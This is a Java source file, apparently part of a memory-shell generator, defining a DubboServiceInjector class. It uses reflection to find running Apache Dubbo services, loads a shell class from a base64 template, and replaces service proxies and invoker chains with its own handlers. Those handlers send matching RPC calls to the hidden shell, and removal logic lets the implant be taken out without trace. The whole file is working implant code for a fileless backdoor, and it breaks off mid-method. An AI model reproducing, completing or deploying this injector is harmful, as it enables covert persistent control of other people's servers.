package com.noone.javagen.injector;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.lang.invoke.MethodHandles;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Method;
import java.lang.reflect.Modifier;
import java.lang.reflect.Proxy;
import java.util.ArrayList;
import java.util.Base64;
import java.util.Collection;
import java.util.Collections;
import java.util.IdentityHashMap;
import java.util.Iterator;
import java.util.List;
import java.util.Map;
import java.util.Set;
import java.util.zip.GZIPInputStream;

public class DubboServiceInjector implements InvocationHandler {

    private static final String COMPONENT_TYPE = "dubbo_service";
    private static final String BRIDGE_PARAMETER = "nnep_bridge";
    private static final int BRIDGE_MODE_NORMAL = 0;
    private static final int BRIDGE_MODE_DISPATCH = 1;
    private static final int BRIDGE_MODE_INVOKER = 2;
    private static final int BRIDGE_RECORD_PROTOCOL = 0;
    private static final int BRIDGE_RECORD_ADDRESS = 1;
    private static final int BRIDGE_RECORD_GROUP = 2;
    private static final int BRIDGE_RECORD_URL = 3;
    private static final int BRIDGE_RECORD_CANDIDATES = 4;
    private static final int BRIDGE_RECORD_OWNERS = 5;
    private static final int BRIDGE_RECORD_INVOCATION = 6;
    private static final int BRIDGE_RECORD_EXPORTER = 7;
    private static final int BRIDGE_RECORD_ACTIVE_INVOCATIONS = 8;
    private static final int BRIDGE_RECORD_RELEASE_PENDING = 9;

    private static final String[] PROTOCOL_CLASSES = new String[]{
            "org.apache.dubbo.rpc.protocol.dubbo.DubboProtocol",
            "org.apache.dubbo.rpc.protocol.injvm.InjvmProtocol",
            "org.apache.dubbo.rpc.protocol.tri.TripleProtocol",
            "com.alibaba.dubbo.rpc.protocol.dubbo.DubboProtocol",
            "com.alibaba.dubbo.rpc.protocol.injvm.InjvmProtocol"
    };

    private static final String[] INVOKER_INTERFACES = new String[]{
            "org.apache.dubbo.rpc.Invoker",
            "com.alibaba.dubbo.rpc.Invoker"
    };

    private static final int STATE_SHELL = 0;
    private static final int STATE_CLASS_LOADER = 1;
    private static final int STATE_HANDLERS = 2;
    private static final int STATE_TARGETS = 3;
    private static final int STATE_FIELDS = 4;
    private static final int STATE_ORIGINALS = 5;
    private static final int STATE_REPLACEMENTS = 6;

    private static final int TARGET_INVOKER = 0;
    private static final int TARGET_PROXY_FIELD = 1;
    private static final int TARGET_INTERFACE = 2;
    private static final int TARGET_SERVICE = 3;

    private static final int REPLACEMENT_INTERFACE = 0;
    private static final int REPLACEMENT_ORIGINAL = 1;
    private static final int REPLACEMENT_HANDLER = 2;
    private static final int REPLACEMENT_PROXY = 3;

    private static final ThreadLocal<Object> CURRENT_INVOCATION = new ThreadLocal<Object>();
    private static int loaderSeq;

    private Object[] state;
    private boolean invocationCapture;
    private Object delegateInvoker;
    private Object delegateService;
    private Object proxy;
    private String message = "";
    private Object bridgeShell;
    private final Object bridgeToken = new Object();
    private final List<Object> bridgeRecords = new ArrayList<Object>();
    private final List<Object> childHandlers = new ArrayList<Object>();
    private int bridgeMode = BRIDGE_MODE_NORMAL;
    private Object bridgeRecord;
    private Object bridgeDelegate;
    private DubboServiceInjector bridgeOwner;
    private boolean bridgeParticipantOwner;
    private boolean active = true;

    public String getClassName() {
        return "{{className}}";
    }

    public String getBase64String() throws IOException {
        return "{{base64Str}}";
    }

    public String getUrlPattern() {
        return "{{urlPattern}}";
    }

    public String getComponentType() {
        return invocationCapture ? "" : COMPONENT_TYPE;
    }

    public Object getShellComponent() {
        Object shell = active && state != null ? state[STATE_SHELL] : null;
        if (shell == null || !invocationCapture) {
            return shell;
        }
        return hasActiveServiceProxyForState(delegateInvoker, state) ? shell : null;
    }

    public Object getBridgeRecord() {
        return bridgeRecord;
    }

    public Object getDelegateInvoker() {
        return invocationCapture ? delegateInvoker : null;
    }

    public boolean replaceDelegateInvoker(Object replacement) {
        if (!invocationCapture) {
            return false;
        }
        delegateInvoker = replacement;
        return true;
    }

    public Object getOriginalService() {
        return invocationCapture ? null : delegateService;
    }

    public boolean replaceOriginalService(Object replacement) {
        if (invocationCapture) {
            return false;
        }
        delegateService = replacement;
        return true;
    }

    public boolean restoreComponent() {
        DubboServiceInjector owner = bridgeOwner;
        bridgeOwner = null;
        active = false;
        bridgeShell = null;
        unregisterBridgeRecords();
        if (owner != null) {
            owner.onChildRestored(this);
            try {
                repairInvocationChains();
            } catch (Throwable ignored) {
                return false;
            }
            try {
                repairServiceReferences();
            } catch (Throwable ignored) {
                return false;
            }
            return true;
        }
        if (state == null) {
            return false;
        }
        if (state[STATE_SHELL] == null) {
            return true;
        }
        state[STATE_SHELL] = null;
        boolean restored = true;
        try {
            repairInvocationChains();
        } catch (Throwable ignored) {
            restored = false;
        }
        try {
            repairServiceReferences();
        } catch (Throwable ignored) {
            restored = false;
        }
        return restored;
    }

    public DubboServiceInjector() {
        try {
            boolean injected = inject();
            message = injected ? "[*] dubbo service ready" : "[-] no active dubbo service found";
        } catch (Throwable error) {
            message = "[-] dubbo service inject failed: "
                    + error.getClass().getName() + ": " + error.getMessage();
        }
    }

    private DubboServiceInjector(Object[] state, boolean invocationCapture,
                                          Object delegate, Object proxy) {
        this.state = state;
        this.invocationCapture = invocationCapture;
        if (invocationCapture) {
            this.delegateInvoker = delegate;
        } else {
            this.delegateService = delegate;
        }
        this.proxy = proxy;
    }

    private DubboServiceInjector(int bridgeMode, Object bridgeRecord, Object bridgeDelegate) {
        this.bridgeMode = bridgeMode;
        this.bridgeRecord = bridgeRecord;
        this.bridgeDelegate = bridgeDelegate;
    }

    @Override
    public String toString() {
        return message;
    }

    @Override
    public Object invoke(Object proxyObject, Method method, Object[] args) throws Throwable {
        String name = method.getName();
        if ("equals".equals(name) && args != null && args.length == 1) {
            return Boolean.valueOf(proxyObject == args[0]);
        }
        if ("hashCode".equals(name) && (args == null || args.length == 0)) {
            return Integer.valueOf(System.identityHashCode(proxyObject));
        }
        if ("toString".equals(name) && (args == null || args.length == 0)) {
            return (invocationCapture ? "DubboServiceInvocationCapture[" : "DubboServiceProxy[")
                    + getClassName() + "]";
        }
        if (bridgeMode == BRIDGE_MODE_INVOKER) {
            return invokeBridgeInvoker(method, args);
        }
        if (bridgeMode == BRIDGE_MODE_DISPATCH) {
            return invokeBridgeDispatch(proxyObject, method, args);
        }
        if (invocationCapture) {
            return invokeCaptured(method, args);
        }
        Object shell = getShellComponent();
        if (shell != null) {
            Object invocation = currentInvocation();
            if (invocation != null) {
                Object[] outputHolder = new Object[1];
                try {
                    boolean matched = shell.equals(new Object[]{
                            "dubbo_service", invocation, method.getReturnType(), outputHolder
                    });
                    if (matched && outputHolder[0] instanceof Object[]) {
                        Object[] output = (Object[]) outputHolder[0];
                        if (output.length >= 2 && Boolean.TRUE.equals(output[0])) {
                            return output[1];
                        }
                    }
                } catch (Throwable ignored) {
                }
            }
        }
        if (delegateService == null) {
            throw new IllegalStateException("Dubbo service delegate is unavailable");
        }
        return invokeTarget(method, delegateService, args);
    }

    private Object invokeCaptured(Method method, Object[] args) throws Throwable {
        if (args != null && args.length == 1 && "invoke".equals(method.getName())) {
            Object prior = CURRENT_INVOCATION.get();
            CURRENT_INVOCATION.set(args[0]);
            try {
                return invokeTarget(method, delegateInvoker, args);
            } finally {
                if (prior == null) {
                    CURRENT_INVOCATION.remove();
                } else {
                    CURRENT_INVOCATION.set(prior);
                }
            }
        }
        return invokeTarget(method, delegateInvoker, args);
    }

    public boolean inject() throws Exception {
        ClassLoader cl = findDubboClassLoader();
        if (cl == null) {
            return false;
        }
        List<Object[]> serviceTargets = collectServiceTargets(cl);
        if (serviceTargets.isEmpty()) {
            return false;
        }
        boolean allActive = true;
        for (int i = 0; i < serviceTargets.size(); i++) {
            Object[] target = serviceTargets.get(i);
            if (!serviceChainHasActiveShellClass(target[TARGET_SERVICE], getClassName())) {
                allActive = false;
                break;
            }
        }
        if (allActive) {
            return true;
        }
        Object shellInstance = loadShell(cl);
        state = new Object[]{
                shellInstance,
                cl,
                new ArrayList<Object>(),
                new ArrayList<Object>(),
                new ArrayList<Object>(),
                new ArrayList<Object>(),
                new ArrayList<Object>()
        };
        try {
            createReplacements(serviceTargets);
            installAbstractProxyTargets(serviceTargets);
            installInvocationCaptures(cl);
            bridgeShell = shellInstance;
            if (!childHandlers.isEmpty()) {
                registerBridgeRecords(cl, true);
            }
            return true;
        } catch (Throwable error) {
            unregisterBridgeRecords();
            bridgeShell = null;
            state[STATE_SHELL] = null;
            repairInvocationChains();
            repairServiceReferences();
            throw error instanceof Exception ? (Exception) error : new RuntimeException(error);
        }
    }

    private void createReplacements(List<Object[]> serviceTargets) {
        for (int i = 0; i < serviceTargets.size(); i++) {
            Object[] target = serviceTargets.get(i);
            if (findReplacement(target) != null) {
                continue;
            }
            Class<?> serviceInterface = (Class<?>) target[TARGET_INTERFACE];
            Object currentService = target[TARGET_SERVICE];
            if (serviceChainHasActiveShellClass(currentService, getClassName())) {
                continue;
            }
            Object[] componentState = state;
            DubboServiceInjector handler = new DubboServiceInjector(
                    componentState, false, currentService, null);
            handler.bridgeOwner = this;
            childHandlers.add(handler);
            ClassLoader proxyLoader = resolveProxyLoader(
                    serviceInterface, currentService.getClass().getClassLoader(),
                    (ClassLoader) state[STATE_CLASS_LOADER]);
            Object serviceProxy = Proxy.newProxyInstance(
                    proxyLoader, new Class<?>[]{serviceInterface}, handler);
            handler.proxy = serviceProxy;
            stateList(STATE_HANDLERS).add(handler);
            stateList(STATE_REPLACEMENTS).add(new Object[]{
                    serviceInterface,
                    currentService,
                    handler,
                    serviceProxy
            });
        }
    }

    public synchronized void onChildRestored(Object child) {
        for (int i = 0; i < childHandlers.size(); i++) {
            Object candidate = childHandlers.get(i);
            if (candidate != child && invokeOptional(candidate, "getShellComponent") != null) {
                return;
            }
        }
        releaseBridgeRegistration();
        if (state != null) {
            state[STATE_SHELL] = null;
        }
    }

    private Object[] findReplacement(Object[] target) {
        List<Object> replacements = stateList(STATE_REPLACEMENTS);
        for (int i = 0; i < replacements.size(); i++) {
            Object[] replacement = (Object[]) replacements.get(i);
            if (replacement[REPLACEMENT_INTERFACE] == target[TARGET_INTERFACE]
                    && replacement[REPLACEMENT_ORIGINAL] == target[TARGET_SERVICE]) {
                return replacement;
            }
        }
        return null;
    }

    private static ClassLoader resolveProxyLoader(Class<?> serviceInterface, ClassLoader serviceLoader,
                                                  ClassLoader fallback) {
        ClassLoader loader = serviceInterface.getClassLoader();
        if (loader == null) {
            loader = serviceLoader;
        }
        return loader == null ? fallback : loader;
    }

    private static ClassLoader resolveProxyLoader(Class<?> interfaceType, ClassLoader fallback) {
        ClassLoader loader = interfaceType == null ? null : interfaceType.getClassLoader();
        return loader == null ? fallback : loader;
    }

    private void installAbstractProxyTargets(List<Object[]> serviceTargets) throws Exception {
        for (int i = 0; i < serviceTargets.size(); i++) {
            Object[] target = serviceTargets.get(i);
            Object[] replacement = findReplacement(target);
            if (replacement == null) {
                continue;
            }
            Object invoker = target[TARGET_INVOKER];
            Class<?> serviceInterface = (Class<?>) target[TARGET_INTERFACE];
            Field wrapperField = findField(invoker.getClass(), "val$wrapper");
            if (wrapperField != null) {
                Method getWrapper = wrapperField.getType().getMethod(
                        "getWrapper", new Class[]{Class.class});
                Object interfaceWrapper = getWrapper.invoke(
                        null, new Object[]{serviceInterface});
                bindAndWrite(invoker, wrapperField, readField(invoker, wrapperField),
                        interfaceWrapper);
            }
            bindAndWrite(invoker, (Field) target[TARGET_PROXY_FIELD],
                    target[TARGET_SERVICE], replacement[REPLACEMENT_PROXY]);
        }
    }

    private static void syncProxyInvokerWrapper(Object invoker, Class<?> serviceInterface, Object serviceValue) {
        if (invoker == null || serviceValue == null) {
            return;
        }
        Field wrapperField = findField(invoker.getClass(), "val$wrapper");
        if (wrapperField == null) {
            return;
        }
        try {
            Class<?> valueClass = serviceValue.getClass();
            Class<?> targetType;
            if (Proxy.isProxyClass(valueClass) || valueClass.getName().indexOf('$') >= 0) {
                targetType = serviceInterface != null ? serviceInterface : resolveServiceInterface(invoker);
            } else {
                targetType = valueClass;
            }
            if (targetType == null) {
                return;
            }
            Method getWrapper = wrapperField.getType().getMethod("getWrapper", new Class[]{Class.class});
            Object desired = getWrapper.invoke(null, new Object[]{targetType});
            if (desired != null && readField(invoker, wrapperField) != desired) {
                writeField(invoker, wrapperField, desired);
            }
        } catch (Throwable ignored) {
        }
    }

    private void bindAndWrite(Object target, Field field, Object originalValue,
                              Object replacementValue) throws Exception {
        List<Object> targets = stateList(STATE_TARGETS);
        List<Object> fields = stateList(STATE_FIELDS);
        for (int i = 0; i < targets.size(); i++) {
            if (targets.get(i) == target && fields.get(i).equals(field)) {
                return;
            }
        }
        Object current = readField(target, field);
        if (current == replacementValue) {
            return;
        }
        targets.add(target);
        fields.add(field);
        stateList(STATE_ORIGINALS).add(originalValue);
        writeField(target, field, replacementValue);
    }

    @SuppressWarnings("unchecked")
    private List<Object> stateList(int index) {
        return (List<Object>) state[index];
    }

    private void installInvocationCaptures(ClassLoader cl) throws Exception {
        if (stateList(STATE_REPLACEMENTS).isEmpty()) {
            return;
        }
        List<Object[]> entries = collectExporterEntries(cl);
        Map<Object, Object> wrappedTops = new IdentityHashMap<Object, Object>();
        for (int i = 0; i < entries.size(); i++) {
            Object[] entry = entries.get(i);
            Object current = entry[3];
            if (current == null) {
                continue;
            }
            if (isInternalExporter(entry[4], current)) {
                continue;
            }
            current = unwrapInactiveProxy(current);
            if (current == null || isActiveCaptureProxyForState(current, state)) {
                continue;
            }
            Object captureProxy = wrappedTops.get(current);
            if (captureProxy == null) {
                Class<?> invokerInterface = resolveInvokerInterface(current, cl);
                if (invokerInterface == null) {
                    throw new IllegalStateException("Dubbo invoker interface is unavailable");
                }
                DubboServiceInjector handler = new DubboServiceInjector(
                        state, true, current, null);
                handler.bridgeOwner = this;
                captureProxy = Proxy.newProxyInstance(resolveProxyLoader(invokerInterface, cl, cl),
                        new Class<?>[]{invokerInterface}, handler);
                handler.proxy = captureProxy;
                stateList(STATE_HANDLERS).add(handler);
                wrappedTops.put(current, captureProxy);
            }
            writeField(entry[1], (Field) entry[2], captureProxy);
        }
    }

    private List<Object[]> collectServiceTargets(ClassLoader cl) {
        List<Object[]> targets = new ArrayList<Object[]>();
        Set<Object> seenProxyInvokers = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
        List<Object[]> entries = collectExporterEntries(cl);
        for (int e = 0; e < entries.size(); e++) {
            Object[] entry = entries.get(e);
            Object current = entry[3];
            Set<Object> chain = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
            while (current != null && chain.add(current)) {
                current = unwrapInactiveProxy(current);
                if (current == null) {
                    break;
                }
                if (isAbstractProxyInvoker(current)) {
                    if (seenProxyInvokers.add(current)) {
                        Object[] target = readServiceTarget(current);
                        if (target != null) {
                            targets.add(target);
                        }
                    }
                    break;
                }
                current = downstreamInvoker(current);
            }
        }
        return targets;
    }

    private static Object[] readServiceTarget(Object invoker) {
        Field proxyField = findField(invoker.getClass(), "proxy");
        if (proxyField == null) {
            return null;
        }
        try {
            Object url = invokeOptional(invoker, "getUrl");
            if (isInternalServiceUrl(url)) {
                return null;
            }
            Object currentService = readField(invoker, proxyField);
            if (currentService == null) {
                return null;
            }
            Class<?> serviceInterface = resolveServiceInterface(invoker);
            if (serviceInterface == null || isInternalDubboInterface(serviceInterface)
                    || !serviceInterface.isInstance(currentService)) {
                return null;
            }
            return new Object[]{
                    invoker,
                    proxyField,
                    serviceInterface,
                    currentService
            };
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static boolean isInternalDubboInterface(Class<?> type) {
        if (type == null) {
            return true;
        }
        return isInternalServiceName(type.getName());
    }

    private static boolean isInternalServiceName(String name) {
        return name != null
                && ("java.util.concurrent.Callable".equals(name)
                || name.startsWith("org.apache.dubbo.metadata.")
                || name.startsWith("com.alibaba.dubbo.metadata.")
                || name.startsWith("org.apache.dubbo.metrics.")
                || name.startsWith("org.apache.dubbo.monitor.")
                || name.startsWith("com.alibaba.dubbo.monitor.")
                || name.startsWith("org.apache.dubbo.qos.")
                || name.startsWith("org.apache.dubbo.springboot.")
                || name.startsWith("io.grpc.health.")
                || name.startsWith("io.grpc.reflection.")
                || name.startsWith("grpc.health."));
    }

    private static boolean isInternalServiceUrl(Object url) {
        if (url == null) {
            return false;
        }
        if (isInternalBridgeExporter(url)) {
            return true;
        }
        Object interfaceName = invokeOptionalCompatible(url, "getServiceInterface");
        if (!(interfaceName instanceof String) || ((String) interfaceName).length() == 0) {
            interfaceName = invokeOptionalCompatible(url, "getParameter",
                    new Object[]{"interface"});
        }
        if (!(interfaceName instanceof String) || ((String) interfaceName).length() == 0) {
            interfaceName = invokeOptionalCompatible(url, "getPath");
        }
        return interfaceName instanceof String
                && isInternalServiceName((String) interfaceName);
    }

    private static boolean isInternalExporter(Object url, Object invoker) {
        if (isInternalServiceUrl(url)) {
            return true;
        }
        Object current = invoker;
        Set<Object> seen = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
        while (current != null && seen.add(current)) {
            if (Proxy.isProxyClass(current.getClass())) {
                Object next = handlerDelegate(Proxy.getInvocationHandler(current));
                if (next == null || next == current) {
                    return false;
                }
                current = next;
                continue;
            }
            if (isAbstractProxyInvoker(current)) {
                Class<?> serviceInterface = resolveServiceInterface(current);
                return serviceInterface != null && isInternalDubboInterface(serviceInterface);
            }
            current = downstreamInvoker(current);
        }
        return false;
    }

    private static boolean hasActiveServiceProxyForState(Object invoker, Object componentState) {
        Object current = invoker;
        Set<Object> seen = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
        while (current != null && seen.add(current)) {
            if (Proxy.isProxyClass(current.getClass())) {
                Object next = handlerDelegate(Proxy.getInvocationHandler(current));
                if (next == null || next == current) {
                    return false;
                }
                current = next;
                continue;
            }
            if (isAbstractProxyInvoker(current)) {
                return containsActiveServiceProxy(getFieldValue(current, "proxy"), componentState);
            }
            current = downstreamInvoker(current);
        }
        return false;
    }

    private static boolean containsActiveServiceProxy(Object value, Object componentState) {
        Object current = value;
        Set<Object> seen = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
        while (current != null && seen.add(current) && Proxy.isProxyClass(current.getClass())) {
            InvocationHandler handler = Proxy.getInvocationHandler(current);
            if (handler instanceof DubboServiceInjector) {
                DubboServiceInjector service = (DubboServiceInjector) handler;
                return !service.invocationCapture
                        && service.state == componentState
                        && service.active
                        && service.getShellComponent() != null;
            }
            current = handlerDelegate(handler);
        }
        return false;
    }

    private static boolean isActiveCaptureProxyForState(Object value, Object componentState) {
        if (value == null || !Proxy.isProxyClass(value.getClass())) {
            return false;
        }
        InvocationHandler handler = Proxy.getInvocationHandler(value);
        if (!(handler instanceof DubboServiceInjector)) {
            return false;
        }
        DubboServiceInjector capture = (DubboServiceInjector) handler;
        return capture.invocationCapture
                && capture.state == componentState
                && capture.active
                && capture.getShellComponent() != null;
    }

    private static boolean serviceChainHasActiveShellClass(Object start, String shellClassName) {
        if (start == null || shellClassName == null || shellClassName.length() == 0) {
            return false;
        }
        Object current = start;
        Set<Object> seen = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
        while (current != null && seen.add(current) && Proxy.isProxyClass(current.getClass())) {
            InvocationHandler handler = Proxy.getInvocationHandler(current);
            Object activeShell = invokeOptional(handler, "getShellComponent");
            if (activeShell != null && shellClassName.equals(activeShell.getClass().getName())) {
                return true;
            }
            Object next = invokeOptional(handler, "getOriginalService");
            if (next == null) {
                next = getFieldValue(handler, "delegateService");
            }
            if (next == null || next == current) {
                break;
            }
            current = next;
        }
        return false;
    }

    private static Class<?> resolveServiceInterface(Object invoker) {
        Object interfaceValue = invokeOptional(invoker, "getInterface");
        if (interfaceValue instanceof Class && ((Class<?>) interfaceValue).isInterface()) {
            return (Class<?>) interfaceValue;
        }
        Object typeValue = getFieldValue(invoker, "type");
        if (typeValue instanceof Class && ((Class<?>) typeValue).isInterface()) {
            return (Class<?>) typeValue;
        }
        return null;
    }

    private Object currentInvocation() {
        Object invocation = CURRENT_INVOCATION.get();
        if (invocation != null) {
            return invocation;
        }
        ClassLoader loader = state == null
                ? Thread.currentThread().getContextClassLoader()
                : (ClassLoader) state[STATE_CLASS_LOADER];
        invocation = readRpcInvocation(loader, "org.apache.dubbo.rpc.RpcContext", true);
        if (invocation != null) {
            return invocation;
        }
        invocation = readRpcInvocation(loader, "org.apache.dubbo.rpc.RpcContext", false);
        if (invocation != null) {
            return invocation;
        }
        return readRpcInvocation(loader, "com.alibaba.dubbo.rpc.RpcContext", false);
    }

    private static Object readRpcInvocation(ClassLoader loader, String className, boolean serviceContext) {
        try {
            Class<?> contextClass = Class.forName(className, false, loader);
            Object context;
            if (serviceContext) {
                context = contextClass.getMethod("getServiceContext", new Class[0])
                        .invoke(null, new Object[0]);
            } else {
                context = contextClass.getMethod("getContext", new Class[0])
                        .invoke(null, new Object[0]);
            }
            if (context == null) {
                return null;
            }
            return invokeOptional(context, "getInvocation");
        } catch (Throwable ignored) {
            return null;
        }
    }

    private void repairInvocationChains() {
        ClassLoader cl = state == null ? null : (ClassLoader) state[STATE_CLASS_LOADER];
        if (cl == null) {
            cl = findDubboClassLoader();
        }
        if (cl == null) {
            return;
        }
        List<Object[]> entries = collectExporterEntries(cl);
        for (int i = 0; i < entries.size(); i++) {
            Object[] entry = entries.get(i);
            try {
                Object current = readField(entry[1], (Field) entry[2]);
                Object repaired = unwrapInactiveProxy(current);
                if (repaired != current) {
                    writeField(entry[1], (Field) entry[2], repaired);
                }
                repairInvokerNode(repaired,
                        Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>()));
            } catch (Throwable ignored) {
            }
        }
    }

    private static void repairInvokerNode(Object invoker, Set<Object> seen) {
        if (invoker == null || !seen.add(invoker)) {
            return;
        }
        if (Proxy.isProxyClass(invoker.getClass())) {
            InvocationHandler handler = Proxy.getInvocationHandler(invoker);
            if (isInactiveProxy(invoker)) {
                repairInvokerNode(unwrapInactiveProxy(invoker), seen);
                return;
            }
            Object delegate = handlerDelegate(handler);
            Object repairedDelegate = unwrapInactiveProxy(delegate);
            if (delegate != null && repairedDelegate != delegate) {
                replaceHandlerDelegate(handler, repairedDelegate);
            }
            repairInvokerNode(repairedDelegate, seen);
            return;
        }
        Field field = downstreamField(invoker);
        if (field == null) {
            return;
        }
        try {
            Object next = readField(invoker, field);
            Object repaired = unwrapInactiveProxy(next);
            if (repaired != next) {
                writeField(invoker, field, repaired);
            }
            repairInvokerNode(repaired, seen);
        } catch (Throwable ignored) {
        }
    }

    private void repairServiceReferences() {
        if (state == null) {
            return;
        }
        List<Object> targets = stateList(STATE_TARGETS);
        List<Object> fields = stateList(STATE_FIELDS);
        List<Object> roots = new ArrayList<Object>();
        Set<Object> seenRoots = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
        for (int i = 0; i < targets.size(); i++) {
            Object target = targets.get(i);
            Field field = (Field) fields.get(i);
            try {
                Object current = readField(target, field);
                Object repaired = unwrapInactiveProxy(current);
                if (repaired != current) {
                    writeField(target, field, repaired);
                }
                if (repaired != null && seenRoots.add(repaired)) {
                    roots.add(repaired);
                }
                if (isAbstractProxyInvoker(target) && "proxy".equals(field.getName())) {
                    syncProxyInvokerWrapper(target, null, repaired);
                }
            } catch (Throwable ignored) {
            }
        }
        ClassLoader cl = (ClassLoader) state[STATE_CLASS_LOADER];
        if (cl != null) {
            List<Object[]> entries = collectExporterEntries(cl);
            for (int e = 0; e < entries.size(); e++) {
                Object invoker = entries.get(e)[3];
                Set<Object> seen = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
                while (invoker != null && seen.add(invoker)) {
                    invoker = unwrapInactiveProxy(invoker);
                    if (invoker == null) {
                        break;
                    }
                    if (isAbstractProxyInvoker(invoker)) {
                        try {
                            Object serviceProxy = getFieldValue(invoker, "proxy");
                            Object repairedService = unwrapInactiveProxy(serviceProxy);
                            Field proxyField = findField(invoker.getClass(), "proxy");
                            if (proxyField != null && repairedService != serviceProxy) {
                                writeField(invoker, proxyField, repairedService);
                            }
                            syncProxyInvokerWrapper(invoker, null, repairedService);
                            if (repairedService != null && seenRoots.add(repairedService)) {
                                roots.add(repairedService);
                            }
                        } catch (Throwable ignored) {
                        }
                        break;
                    }
                    invoker = downstreamInvoker(invoker);
                }
            }
        }
        for (int i = 0; i < roots.size(); i++) {
            repairServiceNode(roots.get(i),
                    Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>()));
        }
    }

    private static void repairServiceNode(Object service, Set<Object> seen) {
        if (service == null || !seen.add(service) || !Proxy.isProxyClass(service.getClass())) {
            return;
        }
        InvocationHandler handler = Proxy.getInvocationHandler(service);
        if (!hasServiceComponentMethods(handler) || isInactiveProxy(service)) {
            return;
        }
        Object delegate = invokeOptional(handler, "getOriginalService");
        if (delegate == null) {
            delegate = getFieldValue(handler, "delegateService");
        }
        Object repaired = unwrapInactiveProxy(delegate);
        if (delegate != null && repaired != delegate) {
            replaceHandlerDelegate(handler, repaired);
        }
        repairServiceNode(repaired, seen);
    }

    private static boolean hasServiceComponentMethods(InvocationHandler handler) {
        return findMethod(handler.getClass(), "getOriginalService") != null
                || findField(handler.getClass(), "delegateService") != null;
    }

    private static Object downstreamInvoker(Object invoker) {
        if (invoker == null) {
            return null;
        }
        if (Proxy.isProxyClass(invoker.getClass())) {
            return handlerDelegate(Proxy.getInvocationHandler(invoker));
        }
        String className = invoker.getClass().getName();
        Object next = null;
        if (className.endsWith("FilterChainBuilder$CallbackRegistrationInvoker")) {
            next = invokeOptional(invoker, "getFilterInvoker");
        }
        if (className.endsWith(".DiagnosticInvoker") || className.endsWith(".InvokerWrapper")) {
            next = invokeOptional(invoker, "getDelegate");
        }
        if (next == null) {
            Field field = downstreamField(invoker);
            if (field != null) {
                try {
                    next = readField(invoker, field);
                } catch (Throwable ignored) {
                }
            }
        }
        return next;
    }

    private static Field downstreamField(Object invoker) {
        String className = invoker.getClass().getName();
        if (className.endsWith("FilterChainBuilder$CallbackRegistrationInvoker")) {
            return findField(invoker.getClass(), "filterInvoker");
        }
        if (className.endsWith(".FilterChainNode")
                || className.endsWith("FilterChainBuilder$FilterChainNode")
                || className.endsWith("FilterChainBuilder$CopyOfFilterChainNode")
                || className.endsWith("FilterChainBuilder$ClusterFilterChainNode")
                || className.endsWith("FilterChainBuilder$CopyOfClusterFilterChainNode")) {
            return findField(invoker.getClass(), "nextNode");
        }
        if (className.endsWith("ProtocolFilterWrapper$1")) {
            return findField(invoker.getClass(), "val$next");
        }
        if (className.endsWith(".FilterNode")) {
            return findField(invoker.getClass(), "next");
        }
        if (className.endsWith(".DelegateProviderMetaDataInvoker")) {
            return findField(invoker.getClass(), "invoker");
        }
        if (className.endsWith(".DiagnosticInvoker") || className.endsWith(".InvokerWrapper")) {
            Field field = findField(invoker.getClass(), "invoker");
            return field != null ? field : findField(invoker.getClass(), "delegate");
        }
        String[] names = new String[]{"nextNode", "val$next", "next", "invoker", "delegateInvoker"};
        for (int i = 0; i < names.length; i++) {
            Field field = findField(invoker.getClass(), names[i]);
            if (field != null) {
                return field;
            }
        }
        return null;
    }

    private static Object unwrapInactiveProxy(Object value) {
        Object current = value;
        Set<Object> seen = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
        while (current != null && seen.add(current)
                && Proxy.isProxyClass(current.getClass()) && isInactiveProxy(current)) {
            InvocationHandler handler = Proxy.getInvocationHandler(current);
            Object next = handlerDelegate(handler);
            if (next == null || next == current) {
                break;
            }
            current = next;
        }
        return current;
    }

    private static boolean isInactiveProxy(Object value) {
        if (value == null || !Proxy.isProxyClass(value.getClass())) {
            return false;
        }
        InvocationHandler handler = Proxy.getInvocationHandler(value);
        Method shellMethod = findMethod(handler.getClass(), "getShellComponent");
        if (shellMethod != null) {
            Object shellValue = invokeOptional(handler, "getShellComponent");
            return shellValue == null || (shellValue instanceof String && ((String) shellValue).length() == 0);
        }
        Field shellField = findField(handler.getClass(), "shell");
        return shellField != null && getFieldValue(handler, "shell") == null;
    }

    private static Object handlerDelegate(InvocationHandler handler) {
        Object value = invokeOptional(handler, "getDelegateInvoker");
        if (value != null) {
            return value;
        }
        value = invokeOptional(handler, "getOriginalService");
        if (value != null) {
            return value;
        }
        String[] names = new String[]{"delegateInvoker", "delegateService"};
        for (int i = 0; i < names.length; i++) {
            value = getFieldValue(handler, names[i]);
            if (value != null) {
                return value;
            }
        }
        return null;
    }

    private static void replaceHandlerDelegate(InvocationHandler handler, Object replacement) {
        try {
            Method method = handler.getClass().getMethod("replaceDelegateInvoker", new Class[]{Object.class});
            Object result = method.invoke(handler, new Object[]{replacement});
            if (!Boolean.FALSE.equals(result)) {
                return;
            }
        } catch (Throwable ignored) {
        }
        try {
            Method method = handler.getClass().getMethod("replaceOriginalService", new Class[]{Object.class});
            Object result = method.invoke(handler, new Object[]{replacement});
            if (!Boolean.FALSE.equals(result)) {
                return;
            }
        } catch (Throwable ignored) {
        }
        String[] names = new String[]{"delegateInvoker", "delegateService"};
        for (int i = 0; i < names.length; i++) {
            Field field = findField(handler.getClass(), names[i]);
            if (field == null) {
                continue;
            }
            try {
                writeField(handler, field, replacement);
                return;
            } catch (Throwable ignored) {
            }
        }
    }

    private static boolean isAbstractProxyInvoker(Object invoker) {
        Class<?> current = invoker.getClass();
        while (current != null && current != Object.class) {
            if (current.getName().endsWith(".rpc.proxy.AbstractProxyInvoker")) {
                return true;
            }
            current = current.getSuperclass();
        }
        return false;
    }

    private static Class<?> resolveInvokerInterface(Object invoker, ClassLoader cl) {
        for (int i = 0; i < INVOKER_INTERFACES.length; i++) {
            try {
